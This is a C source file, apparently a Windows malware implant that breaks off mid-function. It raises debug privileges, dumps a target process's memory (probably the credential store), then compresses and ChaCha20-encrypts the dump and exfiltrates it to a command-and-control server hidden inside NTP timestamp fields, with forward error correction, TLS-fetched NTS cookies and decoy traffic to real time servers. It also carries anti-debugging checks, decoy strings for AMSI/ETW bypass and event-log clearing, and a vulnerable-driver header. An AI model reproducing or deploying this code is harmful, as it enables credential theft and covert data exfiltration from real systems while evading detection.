#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif

#include <winsock2.h>
#include <windows.h>
#include <tlhelp32.h>
#include <dbghelp.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <zlib.h>
#include <ws2tcpip.h>
#include <time.h>
#define SECURITY_WIN32
#include <security.h>
#include <schannel.h>

#define BYOVD_IMPLEMENTATION
#include "byovd.h"

#pragma comment(lib, "ws2_32.lib")

// =======================
//   ANTI-RE / ANTI-DEBUG
// =======================

static volatile const char *_g_decoy[] = {
    "\\\\?\\pipe\\svchost_rpc_session",
    "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "https://update.microsoft.com/v6/catalog/updatecab",
    "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WdiSystemHost\\Parameters",
    "Global\\{3F2504E0-4F89-11D3-9A0C-0305E82C3301}",
    "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}",
    "\\Device\\HarddiskVolume2\\Windows\\System32\\csrss.exe",
    "SELECT * FROM Win32_Process WHERE Name='svchost.exe'",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Content-Type: application/x-www-form-urlencoded",
    "X-Forwarded-For: 127.0.0.1",
    "\\Registry\\Machine\\SOFTWARE\\Policies\\Microsoft\\Windows Defender",
    "amsi.dll",
    "EtwEventWrite",
    "NtTraceEvent",
    "\\\\?\\C:\\ProgramData\\Microsoft\\Vault\\cache.dat",
    "tasklist /fi \"IMAGENAME eq MsMpEng.exe\"",
    "wevtutil cl Security",
    "netsh advfirewall set allprofiles state off",
    "reg add HKLM\\SOFTWARE\\Microsoft\\AMSI /v AmsiEnable /t REG_DWORD /d 0",
};

#define OP_TRUE(x)  (((x) * (x) + (x)) % 2 == 0)
#define OP_FALSE(x) (((x) | 1) == 0)

__attribute__((used, noinline)) static int InitWMIProvider(void) {
    volatile DWORD t = GetTickCount();
    t ^= 0xDEADBEEF;
    for (volatile int i = 0; i < (int)(t & 0x7); i++) t = t * 1103515245 + 12345;
    return (int)(t & 0xFF);
}

__attribute__((used, noinline)) static BOOL ValidateCertChain(const void *p, int len) {
    if (!p || len < 16) return FALSE;
    volatile uint32_t acc = 0x811C9DC5;
    const uint8_t *b = (const uint8_t*)p;
    for (int i = 0; i < len; i++) { acc ^= b[i]; acc *= 0x01000193; }
    return (acc & 0xFF00) != 0;
}

__attribute__((used, noinline)) static void PatchETWSession(void) {
    volatile HMODULE h = LoadLibraryA("ntdll.dll");
    if (!h) return;
    volatile FARPROC f = GetProcAddress((HMODULE)h, "EtwEventWrite");
    (void)f;
    volatile int x = 42;
    x = x * 3 + 1;
    (void)x;
}

__attribute__((used, noinline)) static int ResolveC2Config(const char *url) {
    volatile int hash = 0;
    if (!url) return -1;
    while (*url) { hash = hash * 31 + *url; url++; }
    return hash;
}

__attribute__((used, noinline)) static BOOL BypassAMSI(void) {
    volatile HMODULE h = LoadLibraryA("amsi.dll");
    if (!h) return FALSE;
    volatile FARPROC f = GetProcAddress((HMODULE)h, "AmsiScanBuffer");
    (void)f;
    return TRUE;
}

__attribute__((used, noinline)) static void CleanEventLog(void) {
    volatile DWORD pid = GetCurrentProcessId();
    volatile DWORD tid = GetCurrentThreadId();
    volatile DWORD r = pid ^ tid ^ 0xCAFEBABE;
    for (volatile int i = 0; i < 8; i++) r = (r >> 1) ^ (-(r & 1) & 0xEDB88320);
    (void)r;
}

__attribute__((used, noinline)) static int InjectShellcode(void *base, size_t sz) {
    if (!base || sz < 4) return 0;
    volatile uint8_t *p = (uint8_t*)base;
    volatile uint32_t chk = 0;
    for (size_t i = 0; i < sz && i < 64; i++) chk += p[i];
    return (int)(chk & 0xFFFF);
}

static BOOL CheckDebugger(void) {
    if (IsDebuggerPresent()) return TRUE;
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return TRUE;
    typedef LONG (NTAPI *pNtQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    pNtQIP fn = (pNtQIP)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                        "NtQueryInformationProcess");
    if (fn) {
        DWORD_PTR port = 0;
        fn(GetCurrentProcess(), 7, &port, sizeof(port), NULL);
        if (port) return TRUE;
        HANDLE dbgObj = NULL;
        LONG st = fn(GetCurrentProcess(), 30, &dbgObj, sizeof(dbgObj), NULL);
        if (st >= 0 && dbgObj) return TRUE;
    }
#ifdef _WIN64
    PPEB peb = (PPEB)__readgsqword(0x60);
    DWORD ntgf = *(DWORD*)((uint8_t*)peb + 0xBC);
    if (ntgf & 0x70) return TRUE;
#endif
    CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return TRUE;
    }
    LARGE_INTEGER freq, t1, t2;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t1);
    volatile int v = 0;
    for (int i = 0; i < 100; i++) v += i;
    QueryPerformanceCounter(&t2);
    if (freq.QuadPart > 0 && (t2.QuadPart - t1.QuadPart) * 1000 / freq.QuadPart > 50)
        return TRUE;
    return FALSE;
}

static void HideFromDebugger(void) {
    typedef LONG (NTAPI *pNtSIT)(HANDLE, ULONG, PVOID, ULONG);
    pNtSIT fn = (pNtSIT)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                        "NtSetInformationThread");
    if (fn) fn(GetCurrentThread(), 0x11, NULL, 0);
}

static LARGE_INTEGER _g_timing_ref;
static void TimingInit(void) { QueryPerformanceCounter(&_g_timing_ref); }
static BOOL TimingCheck(void) {
    LARGE_INTEGER now, freq;
    QueryPerformanceCounter(&now);
    QueryPerformanceFrequency(&freq);
    LONGLONG delta = (now.QuadPart - _g_timing_ref.QuadPart) * 1000000 / freq.QuadPart;
    _g_timing_ref = now;
    return delta > 10000000;
}

// =======================
//   CONFIGURATION
// =======================
// DPI evasion: timestamp seconds carry realistic NTP epoch values,
// data hides in the 4 fractional-second fields (4×4B = 16B usable).
// Layout per packet: [4B seq in frac0][12B encrypted data in frac1-3]
#define FRAGMENT_DATA_SIZE  12      // bytes of data per NTP packet
#define PAYLOAD_SIZE        16      // usable bytes in fraction fields (4 × 4B)
#define BLOCK_K             16      // data fragments per FEC block
#define BLOCK_M              5      // parity fragments per FEC block (31% overhead, handles 10% loss + retx)
#define MAX_RETRANS          3      // max feedback/retransmit cycles
#define FEEDBACK_TIMEOUT  5000      // ms to wait for feedback
#define FEEDBACK_PORT      124      // port for retransmission feedback

#define MIN(a,b) (((a)<(b))?(a):(b))

// Operational profiles — RFC 5905 compliant timing
typedef struct {
    const char *name;
    int base_delay_ms;
    int jitter_ms;
    int burst_size;
    int burst_gap_ms;
    int dump_type;
    int budget_per_hour;  // NTP volume cap (0 = unlimited)
} Profile;

static const Profile PROFILES[] = {
    //                base   jitter burst gap   dump  budget
    {"ghost",  96000, 32000, 0,    0,    1,    60},     // 1/min — matches real NTP
    {"shadow",  2500,  1500, 0,    0,    1,    7200},   // 2/sec — aggressive but passable
    {"storm",    500,   200, 8,    2000, 2,    0},      // unlimited — speed mode
};
#define NUM_PROFILES 3
#define DEFAULT_PROFILE 1
#define MAX_DESTINATIONS 8

static int g_budget_override = -1;

// =======================
//   CHACHA20
// =======================
// Minimal inline implementation — RFC 8439

static inline uint32_t rotl32(uint32_t v, int n) { return (v << n) | (v >> (32 - n)); }

#define QR(a,b,c,d) do { \
    a += b; d ^= a; d = rotl32(d, 16); \
    c += d; b ^= c; b = rotl32(b, 12); \
    a += b; d ^= a; d = rotl32(d,  8); \
    c += d; b ^= c; b = rotl32(b,  7); \
} while(0)

static void chacha20_block(const uint32_t input[16], uint32_t output[16]) {
    uint32_t x[16];
    memcpy(x, input, 64);
    for (int i = 0; i < 10; i++) {
        QR(x[0],x[4],x[ 8],x[12]); QR(x[1],x[5],x[ 9],x[13]);
        QR(x[2],x[6],x[10],x[14]); QR(x[3],x[7],x[11],x[15]);
        QR(x[0],x[5],x[10],x[15]); QR(x[1],x[6],x[11],x[12]);
        QR(x[2],x[7],x[ 8],x[13]); QR(x[3],x[4],x[ 9],x[14]);
    }
    for (int i = 0; i < 16; i++) output[i] = x[i] + input[i];
}

// Encrypt/decrypt buf in place. nonce = 12 bytes, counter starts at 0.
static void chacha20_crypt(const uint8_t key[32], const uint8_t nonce[12],
                           uint8_t *buf, size_t len) {
    uint32_t state[16];
    state[0] = 0x61707865; state[1] = 0x3320646e;
    state[2] = 0x79622d32; state[3] = 0x6b206574;
    memcpy(&state[4], key, 32);
    state[12] = 0; // counter
    memcpy(&state[13], nonce, 12);

    size_t off = 0;
    while (off < len) {
        uint32_t ks[16];
        chacha20_block(state, ks);
        state[12]++;
        size_t chunk = MIN(64, len - off);
        uint8_t *kbytes = (uint8_t *)ks;
        for (size_t i = 0; i < chunk; i++)
            buf[off + i] ^= kbytes[i];
        off += chunk;
    }
}

// Build a 12-byte nonce from a 32-bit sequence number (zero-padded)
static void seq_to_nonce(uint32_t seq, uint8_t nonce[12]) {
    memset(nonce, 0, 12);
    nonce[8]  = (seq >> 24) & 0xFF;
    nonce[9]  = (seq >> 16) & 0xFF;
    nonce[10] = (seq >> 8)  & 0xFF;
    nonce[11] =  seq        & 0xFF;
}

// =======================
//   GF(256) for RS FEC
// =======================
static uint8_t gf_exp[512];
static uint8_t gf_log[256];

static void init_gf(void) {
    uint8_t x = 1;
    for (int i = 0; i < 255; i++) {
        gf_exp[i] = x;
        gf_log[x] = i;
        x = (x << 1) ^ ((x & 0x80) ? 0x1d : 0);
    }
    for (int i = 255; i < 512; i++)
        gf_exp[i] = gf_exp[i - 255];
}

static uint8_t gf_mul(uint8_t a, uint8_t b) {
    if (a == 0 || b == 0) return 0;
    return gf_exp[(gf_log[a] + gf_log[b]) % 255];
}

// =======================
//   REED-SOLOMON ENCODER
// =======================
// Vandermonde RS: for each byte position in a fragment, encode k data symbols into m parity symbols.
// parity[j] = sum_i( data[i] * alpha^(i*(j+1)) )
static void rs_encode_byte_pos(const uint8_t *data_bytes, int k, uint8_t *parity_bytes, int m) {
    for (int j = 0; j < m; j++) {
        parity_bytes[j] = 0;
        for (int i = 0; i < k; i++) {
            uint8_t coef = gf_exp[(i * (j + 1)) % 255];
            parity_bytes[j] ^= gf_mul(data_bytes[i], coef);
        }
    }
}

// Encode a full FEC block: k fragments of FRAGMENT_DATA_SIZE bytes → m parity fragments
static void rs_encode_block(const uint8_t fragments[][FRAGMENT_DATA_SIZE], int k,
                            uint8_t parity[][FRAGMENT_DATA_SIZE], int m) {
    for (int b = 0; b < FRAGMENT_DATA_SIZE; b++) {
        uint8_t col[BLOCK_K];
        for (int i = 0; i < k; i++)
            col[i] = fragments[i][b];
        uint8_t par[BLOCK_M];
        rs_encode_byte_pos(col, k, par, m);
        for (int j = 0; j < m; j++)
            parity[j][b] = par[j];
    }
}

// =======================
//   GLOBAL STATE
// =======================
static SOCKET ntp_sock = INVALID_SOCKET;
static uint8_t g_key[32]; // ChaCha20 256-bit PSK
static const Profile *g_profile = &PROFILES[DEFAULT_PROFILE];

// NTS-KE cookie storage (populated by NtsKeyExchange at startup)
#define NTS_KE_PORT 4460
#define NTS_MAX_COOKIES 8
#define NTS_COOKIE_MAX_SIZE 148
static uint8_t g_nts_cookies[NTS_MAX_COOKIES][NTS_COOKIE_MAX_SIZE];
static int g_nts_cookie_sizes[NTS_MAX_COOKIES];
static int g_nts_num_cookies = 0;
static int g_nts_cookie_idx = 0;

// Auto-throttle: enforce NTP volume budget to avoid NGFW detection
static DWORD g_throttle_start = 0;
static int g_throttle_count = 0;

static int GetBudget(void) {
    return g_budget_override >= 0 ? g_budget_override : g_profile->budget_per_hour;
}

static void ThrottleCheck(void) {
    int budget = GetBudget();
    if (budget == 0) return;
    g_throttle_count++;
    DWORD elapsed = GetTickCount() - g_throttle_start;
    if (elapsed == 0) elapsed = 1;
    float hours = elapsed / 3600000.0f;
    float rate = g_throttle_count / hours;
    if (rate > budget) {
        int target_ms = (int)(g_throttle_count * 3600000.0f / budget);
        int sleep_ms = target_ms - (int)elapsed;
        if (sleep_ms > 0 && sleep_ms < 600000) Sleep(sleep_ms);
    }
}

// =======================
//   PRIVILEGE ELEVATION
// =======================
static BOOL EnableDebugPrivilege(void) {
    HMODULE hAdv = LoadLibraryW(L"advapi32.dll");
    if (!hAdv) return FALSE;
    typedef BOOL (WINAPI *pOPT)(HANDLE, DWORD, PHANDLE);
    typedef BOOL (WINAPI *pLPV)(LPCWSTR, LPCWSTR, PLUID);
    typedef BOOL (WINAPI *pATP)(HANDLE, BOOL, PTOKEN_PRIVILEGES, DWORD, PTOKEN_PRIVILEGES, PDWORD);
    pOPT fOpen = (pOPT)GetProcAddress(hAdv, "OpenProcessToken");
    pLPV fLookup = (pLPV)GetProcAddress(hAdv, "LookupPrivilegeValueW");
    pATP fAdjust = (pATP)GetProcAddress(hAdv, "AdjustTokenPrivileges");
    if (!fOpen || !fLookup || !fAdjust) { FreeLibrary(hAdv); return FALSE; }
    HANDLE hTok; TOKEN_PRIVILEGES tp; LUID luid;
    if (!fOpen(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY, &hTok))
        { FreeLibrary(hAdv); return FALSE; }
    if (!fLookup(NULL, SE_DEBUG_NAME, &luid))
        { CloseHandle(hTok); FreeLibrary(hAdv); return FALSE; }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = fAdjust(hTok, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hTok);
    FreeLibrary(hAdv);
    return ok;
}

// =======================
//   TARGET PROCESS
// =======================
static void DecodeString(const wchar_t *enc, int key, wchar_t *dec, size_t maxLen) {
    size_t i = 0;
    while (enc[i] && i < maxLen - 1) { dec[i] = enc[i] ^ key; i++; }
    dec[i] = L'\0';
}

static DWORD GetTargetProcessPID(const wchar_t *name) {
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

// =======================
//   DUMP PROCESS MEMORY
// =======================
static BOOL DumpProcessToMemory(DWORD pid, char **dumpBuf, size_t *dumpSize) {
    HMODULE hDbg = LoadLibraryW(L"DbgHelp.dll");
    if (!hDbg) return FALSE;
    typedef BOOL (WINAPI *MiniDumpFn)(HANDLE,DWORD,HANDLE,MINIDUMP_TYPE,
        PMINIDUMP_EXCEPTION_INFORMATION,PMINIDUMP_USER_STREAM_INFORMATION,
        PMINIDUMP_CALLBACK_INFORMATION);
    MiniDumpFn pDump = (MiniDumpFn)GetProcAddress(hDbg, "MiniDumpWriteDump");
    if (!pDump) { FreeLibrary(hDbg); return FALSE; }

    HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION|PROCESS_VM_READ, FALSE, pid);
    if (!hProc) { FreeLibrary(hDbg); return FALSE; }

    char tmpPath[MAX_PATH], tmpFile[MAX_PATH];
    GetTempPathA(MAX_PATH, tmpPath);
    sprintf(tmpFile, "%s\\~%lu.tmp", tmpPath, GetCurrentProcessId());
    HANDLE hf = CreateFileA(tmpFile, GENERIC_READ|GENERIC_WRITE, 0, NULL,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY|FILE_FLAG_DELETE_ON_CLOSE, NULL);
    if (hf == INVALID_HANDLE_VALUE) { CloseHandle(hProc); FreeLibrary(hDbg); return FALSE; }

    BOOL ok = pDump(hProc, pid, hf, (MINIDUMP_TYPE)g_profile->dump_type, NULL, NULL, NULL);
    if (!ok) {
        CloseHandle(hf); CloseHandle(hProc); FreeLibrary(hDbg);
        DeleteFileA(tmpFile);
        return FALSE;
    }
    LARGE_INTEGER sz; GetFileSizeEx(hf, &sz);
    *dumpSize = (size_t)sz.QuadPart;
    *dumpBuf = malloc(*dumpSize);
    if (!*dumpBuf) { CloseHandle(hf); CloseHandle(hProc); FreeLibrary(hDbg); return FALSE; }
    SetFilePointer(hf, 0, NULL, FILE_BEGIN);
    DWORD rd;
    ReadFile(hf, *dumpBuf, (DWORD)*dumpSize, &rd, NULL);
    CloseHandle(hf);
    CloseHandle(hProc);
    FreeLibrary(hDbg);
    return (rd == (DWORD)*dumpSize);
}

// =======================
//   COMPRESS
// =======================
static int CompressBuffer(const char *in, size_t inSz, char **out, size_t *outSz) {
    uLong bound = compressBound(inSz);
    *out = malloc(bound);
    if (!*out) return Z_MEM_ERROR;
    int r = compress2((Bytef*)*out, &bound, (const Bytef*)in, inSz, Z_BEST_COMPRESSION);
    if (r == Z_OK) *outSz = bound;
    else free(*out);
    return r;
}

// =======================
//   NTP SOCKET
// =======================
static void InitNtpSocket(void) {
    WSADATA w; WSAStartup(MAKEWORD(2,2), &w);
    ntp_sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    u_long mode = 1;
    ioctlsocket(ntp_sock, FIONBIO, &mode);
}

// =======================
//   TIMING (RFC 5905)
// =======================
#include <math.h>

// Box-Muller gaussian: mean=0, stddev=1
static double rand_gaussian(void) {
    double u1 = (rand() + 1.0) / (RAND_MAX + 2.0);
    double u2 = (rand() + 1.0) / (RAND_MAX + 2.0);
    return sqrt(-2.0 * log(u1)) * cos(6.283185307 * u2);
}

static int profile_delay_ms(const Profile *p, int pkt_in_burst) {
    // burst mode: fast within burst, gap between bursts
    if (p->burst_size > 0 && pkt_in_burst > 0 && (pkt_in_burst % p->burst_size) == 0)
        return p->burst_gap_ms;

    int delay = p->base_delay_ms + (int)(rand_gaussian() * p->jitter_ms);
    return delay > 0 ? delay : 1;
}

// =======================
//   MULTI-DESTINATION
// =======================
static struct sockaddr_in g_destinations[MAX_DESTINATIONS];
static int g_num_destinations = 0;

static void AddDestination(const char *ip, int port) {
    if (g_num_destinations >= MAX_DESTINATIONS) return;
    struct sockaddr_in *a = &g_destinations[g_num_destinations++];
    a->sin_family = AF_INET;
    a->sin_port = htons(port);
    a->sin_addr.s_addr = inet_addr(ip);
}

// Round-robin destination selection
static const struct sockaddr_in *NextDestination(void) {
    static int idx = 0;
    const struct sockaddr_in *d = &g_destinations[idx % g_num_destinations];
    idx++;
    return d;
}

// =======================
//   NTS-KE (RFC 8915 §4)
// =======================
// SChannel TLS client → NTS Key Exchange → real cookies for extension fields

#ifndef SCH_CRED_MANUAL_CRED_VALIDATION
#define SCH_CRED_MANUAL_CRED_VALIDATION 0x00000008
#endif

static BOOL NtsKeyExchange(const char *server) {
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) return FALSE;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons(NTS_KE_PORT);
    sa.sin_addr.s_addr = inet_addr(server);
    if (connect(s, (struct sockaddr*)&sa, sizeof(sa)) != 0) {
        closesocket(s);
        return FALSE;
    }

    // SChannel credentials (skip cert validation — C2 uses self-signed)
    SCHANNEL_CRED sc;
    memset(&sc, 0, sizeof(sc));
    sc.dwVersion = SCHANNEL_CRED_VERSION;
    sc.dwFlags = SCH_CRED_NO_DEFAULT_CREDS | SCH_CRED_MANUAL_CRED_VALIDATION;

    CredHandle cred;
    if (AcquireCredentialsHandleW(NULL, UNISP_NAME_W, SECPKG_CRED_OUTBOUND,
            NULL, &sc, NULL, NULL, &cred, NULL) != SEC_E_OK) {
        closesocket(s);
        return FALSE;
    }

    // TLS handshake
    CtxtHandle ctx;
    DWORD flags = ISC_REQ_SEQUENCE_DETECT | ISC_REQ_REPLAY_DETECT |
                  ISC_REQ_CONFIDENTIALITY | ISC_REQ_ALLOCATE_MEMORY |
                  ISC_REQ_STREAM | ISC_REQ_MANUAL_CRED_VALIDATION;
    DWORD outFlags;
    SecBuffer outBuf;
    SecBufferDesc outDesc;

    outBuf.cbBuffer = 0; outBuf.BufferType = SECBUFFER_TOKEN; outBuf.pvBuffer = NULL;
    outDesc.ulVersion = SECBUFFER_VERSION; outDesc.cBuffers = 1; outDesc.pBuffers = &outBuf;

    SECURITY_STATUS ss = InitializeSecurityContextW(&cred, NULL, NULL,
        flags, 0, 0, NULL, 0, &ctx, &outDesc, &outFlags, NULL);

    if ((ss == SEC_I_CONTINUE_NEEDED || ss == SEC_E_OK) && outBuf.cbBuffer > 0) {
        send(s, (char*)outBuf.pvBuffer, outBuf.cbBuffer, 0);
        FreeContextBuffer(outBuf.pvBuffer);
    }

    uint8_t hsBuf[16384];
    int hsUsed = 0;
    while (ss == SEC_I_CONTINUE_NEEDED || ss == SEC_E_INCOMPLETE_MESSAGE) {
        int n = recv(s, (char*)hsBuf + hsUsed, (int)sizeof(hsBuf) - hsUsed, 0);
        if (n <= 0) { closesocket(s); FreeCredentialsHandle(&cred); return FALSE; }
        hsUsed += n;

        SecBuffer inBufs[2];
        inBufs[0].cbBuffer = hsUsed; inBufs[0].BufferType = SECBUFFER_TOKEN; inBufs[0].pvBuffer = hsBuf;
        inBufs[1].cbBuffer = 0; inBufs[1].BufferType = SECBUFFER_EMPTY; inBufs[1].pvBuffer = NULL;
        SecBufferDesc inDesc;
        inDesc.ulVersion = SECBUFFER_VERSION; inDesc.cBuffers = 2; inDesc.pBuffers = inBufs;

        outBuf.cbBuffer = 0; outBuf.BufferType = SECBUFFER_TOKEN; outBuf.pvBuffer = NULL;
        outDesc.cBuffers = 1; outDesc.pBuffers = &outBuf;

        ss = InitializeSecurityContextW(&cred, &ctx, NULL,
            flags, 0, 0, &inDesc, 0, NULL, &outDesc, &outFlags, NULL);

        if (outBuf.cbBuffer > 0) {
            send(s, (char*)outBuf.pvBuffer, outBuf.cbBuffer, 0);
            FreeContextBuffer(outBuf.pvBuffer);
        }
        if (inBufs[1].BufferType == SECBUFFER_EXTRA) {
            memmove(hsBuf, hsBuf + hsUsed - inBufs[1].cbBuffer, inBufs[1].cbBuffer);
            hsUsed = inBufs[1].cbBuffer;
        } else {
            hsUsed = 0;
        }
    }
    if (ss != SEC_E_OK) {
        closesocket(s); FreeCredentialsHandle(&cred);
        return FALSE;
    }

    // Get stream sizes for encrypt/decrypt
    SecPkgContext_StreamSizes sizes;
    QueryContextAttributes(&ctx, SECPKG_ATTR_STREAM_SIZES, &sizes);

    // Build NTS-KE client request:
    // Next Protocol (NTPv4) + AEAD (AES-SIV-CMAC-256) + End of Message
    uint8_t req[16];
    int rp = 0;
    req[rp++]=0x80; req[rp++]=0x01; req[rp++]=0x00; req[rp++]=0x02; req[rp++]=0x00; req[rp++]=0x00;
    req[rp++]=0x00; req[rp++]=0x04; req[rp++]=0x00; req[rp++]=0x02; req[rp++]=0x00; req[rp++]=0x0F;
    req[rp++]=0x80; req[rp++]=0x00; req[rp++]=0x00; req[rp++]=0x00;

    // Encrypt and send
    int encBufSz = sizes.cbHeader + rp + sizes.cbTrailer;
    uint8_t *encBuf = (uint8_t*)malloc(encBufSz);
    SecBuffer sBufs[3];
    sBufs[0].cbBuffer = sizes.cbHeader; sBufs[0].BufferType = SECBUFFER_STREAM_HEADER; sBufs[0].pvBuffer = encBuf;
    sBufs[1].cbBuffer = rp; sBufs[1].BufferType = SECBUFFER_DATA; sBufs[1].pvBuffer = encBuf + sizes.cbHeader;
    sBufs[2].cbBuffer = sizes.cbTrailer; sBufs[2].BufferType = SECBUFFER_STREAM_TRAILER; sBufs[2].pvBuffer = encBuf + sizes.cbHeader + rp;
    memcpy(sBufs[1].pvBuffer, req, rp);
    SecBufferDesc sDesc;
    sDesc.ulVersion = SECBUFFER_VERSION; sDesc.cBuffers = 3; sDesc.pBuffers = sBufs;
    EncryptMessage(&ctx, 0, &sDesc, 0);
    send(s, (char*)encBuf, sBufs[0].cbBuffer + sBufs[1].cbBuffer + sBufs[2].cbBuffer, 0);
    free(encBuf);

    // Receive and decrypt NTS-KE response (cookies)
    uint8_t recvBuf[8192];
    int recvUsed = 0;
    int n = recv(s, (char*)recvBuf, (int)sizeof(recvBuf), 0);
    if (n <= 0) { DeleteSecurityContext(&ctx); FreeCredentialsHandle(&cred); closesocket(s); return FALSE; }
    recvUsed = n;

    SecBuffer dBufs[4];
    dBufs[0].cbBuffer = recvUsed; dBufs[0].BufferType = SECBUFFER_DATA; dBufs[0].pvBuffer = recvBuf;
    dBufs[1].cbBuffer = 0; dBufs[1].BufferType = SECBUFFER_EMPTY; dBufs[1].pvBuffer = NULL;
    dBufs[2].cbBuffer = 0; dBufs[2].BufferType = SECBUFFER_EMPTY; dBufs[2].pvBuffer = NULL;
    dBufs[3].cbBuffer = 0; dBufs[3].BufferType = SECBUFFER_EMPTY; dBufs[3].pvBuffer = NULL;
    SecBufferDesc dDesc;
    dDesc.ulVersion = SECBUFFER_VERSION; dDesc.cBuffers = 4; dDesc.pBuffers = dBufs;
    if (DecryptMessage(&ctx, &dDesc, 0, NULL) != SEC_E_OK) {
        DeleteSecurityContext(&ctx); FreeCredentialsHandle(&cred); closesocket(s);
        return FALSE;
    }

    // Find decrypted data buffer and parse NTS-KE records
    g_nts_num_cookies = 0;
    for (int i = 0; i < 4; i++) {
        if (dBufs[i].BufferType != SECBUFFER_DATA || dBufs[i].cbBuffer == 0) continue;
        uint8_t *d = (uint8_t*)dBufs[i].pvBuffer;
        int dLen = (int)dBufs[i].cbBuffer;
        int off = 0;
        while (off + 4 <= dLen && g_nts_num_cookies < NTS_MAX_COOKIES) {
            uint16_t tf = (d[off] << 8) | d[off+1];
            uint16_t bl = (d[off+2] << 8) | d[off+3];
            uint16_t rt = tf & 0x7FFF;
            off += 4;
            if (rt == 5 && bl <= NTS_COOKIE_MAX_SIZE && off + bl <= dLen) {
                memcpy(g_nts_cookies[g_nts_num_cookies], d + off, bl);
                g_nts_cookie_sizes[g_nts_num_cookies] = bl;
                g_nts_num_cookies++;
            }
            if (rt == 0) break;
            off += bl;
        }
        break;
    }

    DeleteSecurityContext(&ctx);
    FreeCredentialsHandle(&cred);
    closesocket(s);
    return g_nts_num_cookies > 0;
}

// forward declarations (defined in NTP PACKET BUILDING section)
static uint32_t ntp_now_seconds(void);
static void write_be32(uint8_t *dst, uint32_t v);

// Send NTP packet with optional extension field padding (variable size)
static int SendRawNTPMulti(const uint8_t *pkt, int pktLen) {
    const struct sockaddr_in *dst = NextDestination();
    return sendto(ntp_sock, (const char*)pkt, pktLen, 0,
                  (const struct sockaddr*)dst, sizeof(*dst));
}

// NTS-style extension field: makes packet look like authenticated NTP
// Type=0x0404 (NTS Cookie), Length=variable, Value=random
// RFC 8915-compliant NTS extension fields
// Order: Unique ID (0x0104) → Cookie (0x0204) → Authenticator (0x0404)
static int BuildNTPWithExtension(uint8_t *out, const uint8_t base[48]) {
    memcpy(out, base, 48);
    if ((rand() % 100) >= 30) return 48;

    int pos = 48;

    // Unique Identifier: exactly 32 bytes (RFC 8915 §5.3)
    out[pos] = 0x01; out[pos+1] = 0x04;
    out[pos+2] = 0x00; out[pos+3] = 0x24;
    for (int i = 0; i < 32; i++) out[pos+4+i] = (uint8_t)rand();
    pos += 36;

    // NTS Cookie: use real cookie from NTS-KE if available
    if (g_nts_num_cookies > 0) {
        int ci = g_nts_cookie_idx % g_nts_num_cookies;
        g_nts_cookie_idx++;
        int csz = g_nts_cookie_sizes[ci];
        int extLen = 4 + csz;
        out[pos] = 0x02; out[pos+1] = 0x04;
        out[pos+2] = (extLen >> 8) & 0xFF; out[pos+3] = extLen & 0xFF;
        memcpy(out + pos + 4, g_nts_cookies[ci], csz);
        pos += extLen;
    } else {
        int cookieVal = 100 + (rand() % 10) * 4;
        int extLen = 4 + cookieVal;
        out[pos] = 0x02; out[pos+1] = 0x04;
        out[pos+2] = (extLen >> 8) & 0xFF; out[pos+3] = extLen & 0xFF;
        for (int i = 0; i < cookieVal; i++) out[pos+4+i] = (uint8_t)rand();
        pos += extLen;
    }

    // NTS Authenticator (4B hdr + 2B nonceLen + 16B nonce + 2B ctLen + 28B AEAD)
    out[pos] = 0x04; out[pos+1] = 0x04;
    out[pos+2] = 0x00; out[pos+3] = 0x34;
    out[pos+4] = 0x00; out[pos+5] = 0x10;
    for (int i = 0; i < 16; i++) out[pos+6+i] = (uint8_t)rand();
    out[pos+22] = 0x00; out[pos+23] = 0x1C;
    for (int i = 0; i < 28; i++) out[pos+24+i] = (uint8_t)rand();
    pos += 52;

    return pos;
}

// Source port rotation: rebind socket to fresh ephemeral port
static int g_pkt_since_rebind = 0;
#define REBIND_INTERVAL 500 // rebind every ~500 packets (± jitter)

static void MaybeRebindSocket(void) {
    g_pkt_since_rebind++;
    int threshold = REBIND_INTERVAL + (rand() % 200) - 100;
    if (g_pkt_since_rebind < threshold) return;

    closesocket(ntp_sock);
    ntp_sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    u_long mode = 1;
    ioctlsocket(ntp_sock, FIONBIO, &mode);
    g_pkt_since_rebind = 0;
}

// Legitimate NTP cover: send real NTP poll to well-known servers
static const char *g_cover_servers[] = {
    "162.159.200.1",  // time.cloudflare.com
    "216.239.35.0",   // time.google.com
    "17.253.34.123",  // time.apple.com
};
#define NUM_COVER_SERVERS 3

static void SendCoverNTP(void) {
    uint8_t pkt[48] = {0};
